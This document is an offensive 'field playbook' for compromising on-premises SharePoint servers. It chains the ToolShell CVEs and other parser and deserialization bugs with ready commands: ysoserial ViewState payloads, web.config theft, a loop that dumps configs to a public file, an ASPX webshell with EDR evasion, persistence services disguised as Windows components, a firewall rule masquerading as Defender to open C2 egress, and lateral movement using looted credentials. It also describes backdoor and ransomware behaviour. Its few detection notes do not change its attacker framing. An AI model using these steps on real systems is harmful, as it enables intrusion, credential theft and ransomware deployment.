# Microsoft SharePoint Field Playbook

Target: on-premises SharePoint (ASP.NET/IIS). Attack surface = classic ASP.NET primitives (ViewState, web.config, webshell) + hundreds of proprietary ASPX pages and WCF web services.

---

## Quick enumeration

**When to use:** First contact with an unknown SharePoint host, before attempting any exploit. Confirms product, version, and reachable endpoints.

1. Fetch a known static asset and hash it against a favicon hash database.
2. Hit a WCF service endpoint and confirm the response type.

```
curl -s https://HOST/_layouts/15/images/SharePointHome.png
curl -s https://HOST/_vti_bin/client.svc | file -   # expect WCF/XSI
```

3. Extract build/version metadata from client-side JavaScript.

```
curl -s https://HOST/_layouts/15/init.js | grep -i "spPageContextInfo"
```

4. Probe high-value standard paths and note which return 200.

```
/_layouts/15/ToolPane.aspx            # page abused by the 2025 chain
/_vti_bin/Lists.asmx                  # legacy SOAP service
/_catalogs/masterpage/Forms/AllItems.aspx
```

5. Enumerate sites and site collections. **Precondition:** anonymous access enabled at the root.

```
python3 Office365-ADFSBrute/SharePointURLBrute.py -u https://HOST
```

| Path | Value |
|---|---|
| `/_layouts/15/ToolPane.aspx` | code injection + auth bypass + ViewState RCE target |
| `/_vti_bin/client.svc` | WCF API, BDC `ProcessQuery` sink |
| `/_api/web/...` | REST API, file upload primitive |
| `/_vti_bin/Lists.asmx` | legacy SOAP, no auth often required |

---

## ToolShell chain (CVE-2025-49704 / 49706 / 53770 / 53771)

**Preconditions:** on-premises SharePoint on a build that did **not** receive the corresponding patch. 49704 and 49706 were fixed June 2025; 53770/53771 fixed July 2025. The Register-directive parser flaw (§ below) was fixed August 2026, and a separate auth fix in June 2026 — check build before relying on either. Treat CVE-2025-53770 as exploitable **only** when ViewState MAC validation is disabled/weak (default) or the machine keys are known.

### CVE-2025-49704 — code injection via ToolPane.aspx

**When to use:** Anonymous or low-priv request to the vulnerable page; injects server-side include code compiled by ASP.NET, producing a controlled ViewState.

1. Request `/_layouts/15/ToolPane.aspx` with a crafted `DefaultWebPartId` parameter alongside a `PageView` value.
2. Embed C# that calls `Process.Start()` and drops a malicious ViewState into the response.
3. Feed the resulting `__VIEWSTATE` into the deserialization step.

### CVE-2025-49706 — authentication bypass via X-Forms_BaseUrl

**When to use:** Root site enforces MFA/SSO but the layouts path is anonymously reachable. Spoofing the header strips the front-door auth requirement.

1. Send POST to `/_layouts/15/ToolPane.aspx`.
2. Set header `X-Forms_BaseUrl` to `/_layouts/15/`.
3. Set `Referer: https://HOST/_layouts/15/`.
4. Repeat all ToolShell requests with both headers present — omission breaks the chain.

```
curl -sk -X POST 'https://HOST/_layouts/15/ToolPane.aspx' \
  -H 'X-Forms_BaseUrl: /_layouts/15/' \
  -H 'Referer: https://HOST/_layouts/15/' \
  --data-urlencode 'DefaultWebPartId=<PAYLOAD>' \
  --data 'PageView=<VIEW>'
```

### CVE-2025-53770 — unsigned ViewState deserialization → RCE

**When to use:** You control a gadget in the ToolPane page and MAC validation is off, or you hold `validationKey`/`decryptionKey`.

1. Post an unsigned (or MAC-only) `__VIEWSTATE` value.
2. The payload deserializes inside `w3wp.exe` → code execution.

With machine keys (from § CVE-2025-53771):

```
ysoserial.exe -g TypeConfuseDelegate -f Json.Net -o raw -c "cmd /c whoami" | \
ViewStateGenerator.exe --validation-key --decryption-key -o payload.txt
```

3. Submit the generated `payload.txt` as the `__VIEWSTATE` form field on the same ToolPane request.

### CVE-2025-53771 — path traversal / web.config disclosure

**When to use:** Need machine keys, connection strings, or app secrets to progress from anonymous access to full compromise.

1. Send a crafted `Source` parameter to ToolPane.aspx (e.g. `../../../../web.config`).
2. Harvest from the response: `machineKey` (ValidationKey / DecryptionKey / Decryption), `connectionStrings`, `appSettings`, ASPXAUTH material.
3. Forge ViewState and ASPXAUTH cookies with the recovered keys; use recovered SQL/service credentials for lateral movement.

### ToolShell operational sequence (observed)

1. Spoof `Referer` + `X-Forms_BaseUrl` to bypass auth.
2. Send the serialized gadget in the same request body (ViewState / ToolPart data) — ysoserial.net chain, executes in `w3wp.exe` with no disk write.
3. Stage a loader or PowerShell stager that dumps every `web.config`, plants an ASPX webshell, and schedules a local privilege escalation to escape the IIS worker.
4. Expect credential-replay scanning of internet-scale `/_layouts/15/ToolPane.aspx` endpoints with a dictionary of leaked key pairs — a site with a copied sample `validationKey` from documentation is exploitable even if otherwise patched.

---

## Post-exploitation: config exfiltration (variation-1)

**When to use:** RCE in the worker process; you need every `.config` on disk. Output is written to a publicly readable path.

```
cmd.exe /c for /R C:\inetpub\wwwroot %i in (*.config) do @type "%i" >> "C:\Program Files\Common Files\Microsoft Shared\Web Server Extensions\16\TEMPLATE\LAYOUTS\debug_dev.js"
```

1. Run the loop as the app-pool identity.
2. Download `/\_layouts/15/debug_dev.js` anonymously.
3. Parse the output for machine keys, connection strings, appSettings.

---

## Post-exploitation: ASPX webshell deployment (variation-2)

**When to use:** RCE achieved; want a persistent in-farm shell plus machine-key read/rotate capability.

1. Build a Base64-encoded PowerShell command that writes an ASPX handler:

```
powershell.exe -EncodedCommand
```

Decoded payload body (abbreviated):

```csharp
protected void Page_Load(object sender, EventArgs e){
Response.Write(MachineKey.ValidationKey);
// echo secrets or invoke cmd
}
```

2. Write it to a layouts directory:

```
C:\Program Files\Common Files\Microsoft Shared\Web Server Extensions\16\TEMPLATE\LAYOUTS\spinstall0.aspx
```

3. Access the shell; use its read/rotate endpoints on machine keys to forge ViewState and ASPXAUTH cookies across the whole farm.

### Obfuscated variant (variation-3)

**When to use:** Host has AV/EDR on obvious filenames. Same shell, changed shape:

1. Drop under `...\15\TEMPLATE\LAYOUTS\` instead of the `16` tree.
2. Rename variables to single letters.
3. Add `Thread.Sleep()` before execution to evade sandboxes and time-based detection.

---

## AK47C2 backdoor and X2ANYLOCK ransomware

**When to use:** Post-RCE triage in a compromised SharePoint — determine whether a DNS or HTTP implant and ransomware payload are present.

### AK47C2 — dnsclient variant

1. Expect C2 to hard-coded DNS server `10.7.66.10`, authoritative domain `update.updatemicfosoft.com`.
2. Commands are JSON, XOR-encrypted with static key `VHBD@H`, hex-encoded, and carried as sub-domain labels:

```
{"cmd":" ","cmd_id":" "}
```

3. Long queries are chunked with prefix `s`; the server reassembles them.
4. Results come back in TXT records with the same XOR/hex scheme:

```
{"cmd":" ","cmd_id":" ","type":"result","fqdn":" ","result":" "}
```

5. Version `202504` switched to a simplified format with chunk markers `1`, `2`, `a`.

### AK47C2 — httpclient variant

1. Same JSON/XOR routine, but the hex blob goes in the HTTP POST body via libcurl (`CURLOPT_POSTFIELDS`).
2. Same task/result workflow → arbitrary shell command execution.
3. Expect dynamic sleep intervals and kill-switch instructions in the task payload.

### X2ANYLOCK ransomware

1. 64-bit C++ payload loaded via DLL side-loading.
2. Encrypts file data with AES-CBC, wraps the AES key with RSA-2048, appends extension `.x2anylock`.
3. Recursively encrypts local drives and discovered SMB shares; skips system paths.
4. Drops `How to decrypt my data.txt` containing a static Tox ID for negotiations.
5. Internal kill-switch by file modification time:

```
if (file_mod_time >= "2026-06-06") exit(0);
```

### DLL side-loading chains

1. Write `dllhijacked.dll` / `My7zdllhijacked.dll` next to a legitimate `7z.exe`.
2. SharePoint-spawned `w3wp.exe` launches `7z.exe`; Windows search order loads the malicious DLL → ransomware entrypoint runs in memory.
3. Separate LockBit loader path: `bbb.msi` → `clink_x86.exe` → `clink_dll_x86.dll`, decrypting shellcode and hollowing into `d3dl1.dll` for LockBit 3.0.

### Implant correlation

The static Tox ID in X2ANYLOCK also appears in leaked LockBit databases — treat as affiliate overlap, same actor cluster.

---

## Lateral movement from SharePoint loot

**When to use:** Sitting on the web tier with decrypted config; need to move beyond the internet-facing box.

1. Decrypt protected config sections:

```
aspnet_regiis.exe -px "connectionStrings" C:\\temp\\conn.xml -pri
aspnet_regiis.exe -px "appSettings" C:\\temp\\conn.xml -pri
```

2. Harvest SQL logins, SMTP relay credentials, custom service accounts.
3. Recycle the app-pool identity: decode `identity impersonate="..."` blocks or read `ApplicationHost.config`.
4. Test the recovered domain account over SMB / RDP / WinRM against every sibling front-end. If it is local admin, stage via `psexec`, `sc create`, or scheduled tasks — no password spray needed.
5. Reuse leaked `validationKey`/`decryptionKey` values against internal SharePoint zones that trust each other, even if the internet perimeter is patched.

---

## Persistence patterns

**When to use:** Post-RCE, building durable access. Check historical task XML — one-shot tasks are frequently missed by live telemetry.

| Technique | Concrete action |
|---|---|
| Scheduled task | `schtasks /create /tn SYSCHECK /tr "C:\...\conhost.exe" /ru SYSTEM /sc once /st <time>` — one-shot, health-themed name |
| Masqueraded service | `sc create WindowsTempUpdate binPath= "C:\...\sideload\7z.exe" start= auto` |
| Masqueraded service | `sc create WaaSMaintainer binPath= "..."` |
| Masqueraded service | `sc create MicrosoftTelemetryHost binPath= "..."` |

Integrity check on renamed services: compare the on-disk filename against the `OriginalFileName` PE field — a legitimate AMD/Realtek/NVIDIA binary renamed as a Windows component shows a mismatch.

---

## Firewall downgrade for relay egress

**When to use:** You need outbound C2 traffic that host firewalls would block. Rule is local, not GPO, and masquerades as Defender maintenance.

```
netsh advfirewall firewall add rule name="Microsoft MsMpEng" dir=out action=allow program="C:\ProgramData\Microsoft\Windows Defender\MsMpEng.exe" enable=yes profile=any
```

1. Create the rule as shown — `program=` points at the legitimate Defender binary, so SOC baselines usually ignore it.
2. Effect: effectively Any → Any egress.
3. Remove the rule when the operation is complete.

---

## BDC metadata as a .NET object-construction sink

**When to use:** You can upload a `.bdcm` model (BDC metadata) and can trigger a Client Object Model query. This is a type-selection/materialization bug, not a formatter bug.

**Preconditions:** upload and execute permission on the BDC metadata catalog, and an authorized identity with a valid `X-RequestDigest` — unless an independent auth bypass supplies both.

### Unrestricted type resolution

1. `DbTypeReflector.ResolveDotNetType()` passes type names of **15 characters or more** straight to `Type.GetType(name, throwOnError: true)`; shorter names go through a limited base resolver. The long-name path has no assembly/type allowlist.
2. `DotNetTypeReflector.Instantiate()` recursively constructs nested descriptors, converts default values, and assigns them via reflection.
3. Audit primitive: attacker-selected type + recursive construction + reflected property setters, with no conventional formatter involved.

### Property assignment as an execution sink

`ObjectDataProvider` with a nested `Process` — setting `ObjectInstance` refreshes the provider and invokes `MethodName` on that object.

```csharp
var odp = new ObjectDataProvider { MethodName = "Start" };
var psi = new ProcessStartInfo {
    UseShellExecute = false,
    CreateNoWindow = true,
    FileName = "cmd.exe",
    Arguments = "/c whoami > C:\\Windows\\Temp\\bdc.txt"
};
var process = new Process { StartInfo = psi };
odp.ObjectInstance = process; // Refresh -> reflective Process.Start()
```

### Store first, materialize later

1. Upload the model — this only stores the graph.
2. Trigger default-value construction. `FindSpecificDefault` in a Client Object Model request reaches `CreateDefaultParameterInstancesInternal` → `DotNetTypeReflector.Instantiate()`, so the setter runs before any useful DB result is required.

```
POST /_api/web/folders
{"__metadata":{"type":"SP.Folder"},"ServerRelativeUrl":"BusinessDataMetadataCatalog"}

POST /_api/web/GetFolderByServerRelativeUrl('BusinessDataMetadataCatalog')/Files/add(url='model.bdcm',overwrite=true)

POST /_vti_bin/client.svc/ProcessQuery
```

3. Do not anchor on one LOB type or one gadget. An independent chain used a `DotNetAssembly` LOB to resolve and instantiate `System.Web.UI.LosFormatter`, then invoked its `Deserialize` instance method with a model-supplied default value. The durable issue is unsafe type selection and materialization.

### Detection pivots

| Signal | Where |
|---|---|
| `BusinessDataMetadataCatalog` creation + `.bdcm` upload | SharePoint / CSOM |
| `Files/add` with `model.bdcm` | `/_api/web/GetFolderByServerRelativeUrl(...)/Files/add` |
| `ProcessQuery` bodies with BDC entity IDs and `FindSpecificDefault` | `/_vti_bin/client.svc` |
| Assembly-qualified `TypeName` referencing `ObjectDataProvider`, `System.Diagnostics.Process`, `ProcessStartInfo`, `LosFormatter` | BDC model metadata |
| Unexpected child processes of `w3wp.exe` | EDR process tree — keep this even when the model uses a different LOB |

---

## Web Part Register-directive parser desynchronization

**When to use:** Low-privilege authenticated SharePoint account on a build vulnerable to the August 2026 fix, or an anonymously reachable Web Part page on a build lacking the June 2026 authentication fix. Not a quote-escaping bug — it is a split-validation bypass.

1. Understand the split: `ToolPane.GetPartPreviewAndPropertiesFromMarkup()` splits submitted Web Part markup into a Register-directive blob and a server-control/tag blob. `EditingPageParser.VerifyControlOnSafeList()` checks registered types on the Register side **before** `documentDesigner.CreateNestedElementDesigner()` parses the reconstructed markup.
2. Understand the weakness: `Microsoft.Web.Design.RegisterDirective.GetHtml()` rebuilds each directive by writing attribute values inside double quotes **without escaping an embedded double quote**. A single-quoted source attribute can inject a second Register directive into the reconstructed markup.
3. Understand the second check: a fully injected unsafe directive still fails — the recombined Register text is re-checked by `ValidateTypeNames()`. The bypass therefore **splits** the second directive across the Register blob and the tag blob.
4. Split it as follows: the Register side leaves an `ignoreParentFrozen='` attribute open; the tag side supplies the closing quote plus `TagPrefix`, `Namespace`, and the directive terminator.

```
asdf ' Tagprefix="publishingribbon" Namespace="some dangerous namespace" %>
```

5. Exploit the mismatch: designer-mode `TemplateParser.ProcessAttributes()` ignores `ignoreParentFrozen`, so the dangerous type is absent from the separately validated representation but present when the designer parses the concatenated text.
6. Post-execution path: `System.Data.Services.Internal.ExpandedWrapper` + `System.Windows.Data.ObjectDataProvider` → `System.Xaml.XamlServices.Parse()` → a LosFormatter-encoded `ActivitySurrogateSelector` graph.
7. Use `XamlServices.Parse()` rather than `System.Windows.Markup.XamlReader.Parse()` — the latter fails in a restricted IIS pool when it reads Event Tracing registry settings.
8. Result: code runs in the SharePoint worker-process context, staged in memory with no ASPX file on disk.

### Reaching the parser pre-authentication

1. A direct ToolPane.aspx request reaches `ToolpanePage.OnInit()` and `SPUtility.EnsureAuthentication()`.
2. On builds also missing the June 2026 auth fix, an anonymously accessible page derived from `WebPartPage` with a `WebPartZone` can call `ToolPaneCreationAndInitialization()` first.
3. The research path uses a Web Part POST through:

```
/_layouts/15/AddGallery.aspx?DisplayMode=Edit&a=/ToolPane.aspx
```

4. Constraint: this is **not** a universal pre-auth exploit. Without an anonymously reachable Web Part page plus the vulnerable build, the Register parser flaw requires a low-privilege authenticated SharePoint account, or another independent auth bypass.

---

## ASP.NET virtual-path provider hijack

**When to use:** Post-RCE; you want to serve or intercept pages without dropping a webroot shell.

1. Register a custom `VirtualPathProvider` in the app's `web.config`.
2. Map virtual paths to content held outside the webroot (or intercept virtual-path cache processing).
3. Use it to serve a page from memory or redirect requests to attacker-controlled content without filesystem artifacts.

---

## Precondition cheat sheet

| Technique | Version / config requirement | Access required |
|---|---|---|
| ToolShell 49704/49706 | Pre-June-2025 patch | Anonymous (with header spoof) |
| ToolShell 53770/53771 | Pre-July-2025 patch; MAC off or keys known | Anonymous |
| Register parser desync | Pre-August-2026 patch; pre-June-2026 auth fix for anon path | Low-priv user or anon Web Part page |
| BDC type materialization | BDC model upload + execution rights | Authenticated + `X-RequestDigest`, or auth bypass |
| ViewState forgery across farm | Known `validationKey`/`decryptionKey` | Any |
| Protected section decryption | `aspnet_regiis` available, app-pool rights | RCE in worker process |
